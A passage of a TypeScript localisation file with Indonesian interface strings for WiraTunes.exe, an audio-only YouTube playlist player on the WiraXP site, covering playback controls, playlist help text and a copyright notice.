		prevTrack: 'Trek Sebelumnya',
		nextTrack: 'Trek Berikutnya',
		rewind15s: 'Mundur 15 detik',
		forward15s: 'Maju 15 detik',
		play: 'Putar',
		pause: 'Jeda',
		cycleSpeedTitle: 'Ubah kecepatan pemutaran',
		seekAriaLabel: 'Geser durasi lagu',
		volShort: 'VOL',
		volumeAriaLabel: 'Volume',
		loadingTrack: 'Memuat trek...',
		playlistCount: (count: number) => `DAFTAR AUDIO (${count})`,
		resetDefault: 'Reset Bawaan',
		watchOriginalTitle: 'Lihat video asli di YouTube',
		removeTrackTitle: 'Hapus dari daftar',
		urlPlaceholder: 'Tempel link YouTube (youtu.be / youtube.com)...',
		customTitlePlaceholder: 'Judul kustom (opsional)...',
		addButton: '+ TAMBAH',
		adding: 'MEMUAT...',
		embedDisclaimer: 'Audio diputar via YouTube Embed resmi (bukan aset milik WiraXP).',
		clickToWatchVideo: 'Klik untuk melihat videonya',
		invalidUrl: 'Link YouTube tidak valid. Tempel URL video YouTube yang benar.',
		alreadyInPlaylist: 'Lagu sudah ada di daftar, langsung diputar!',
		addedTrack: (title: string) => `Ditambahkan: ${title}`,
		whatIsTitle: 'Apa Itu WiraTunes.exe?',
		audioOnlyDesc: 'WiraTunes.exe memutar musik lo-fi, ambience game, podcast, ceramah, atau video YouTube apa pun dalam mode suara saja (Audio-Only) tanpa memenuhi layar dengan jendela video, sehingga kamu tetap fokus mengerjakan tantangan di WiraXP.',
		deckControlsTitle: 'Cara Menggunakan & Kontrol Deck',
		guideControlAddLabel: 'Tambah Video / Lagu Sendiri:',
		guideControlAddDesc: 'Tempel link YouTube (youtu.be atau youtube.com/watch?v=...) pada kolom bawah lalu klik + TAMBAH. Judul video diambil otomatis dan tersimpan di browser.',
		guideControlNavLabel: 'Kontrol Navigasi Cepat:',
		guideControlNavDesc: 'Gunakan -15s / +15s untuk mundur atau maju 15 detik, dan klik tombol Speed (1x → 2x) untuk mempercepat pemutaran podcast atau materi belajar.',
		guideControlPlaylistLabel: 'Kelola Daftar Lagu:',
		guideControlPlaylistDesc: 'Klik judul mana pun di daftar untuk langsung memutar, atau tekan tombol X di sebelah kanan item untuk menghapusnya.',
		copyrightTitle: 'Catatan Hak Cipta & Sumber Audio',
		copyrightDesc: 'Seluruh musik bawaan maupun tautan yang ditambahkan pengguna bukan milik WiraXP dan diputar langsung melalui YouTube Iframe Player API resmi. Semua hak cipta dan tayangan tetap milik kreator asli di YouTube.',
		copyrightWatchHint: 'Gunakan tombol "Tonton di YouTube" untuk mengunjungi video sumber secara langsung.'
	}
};
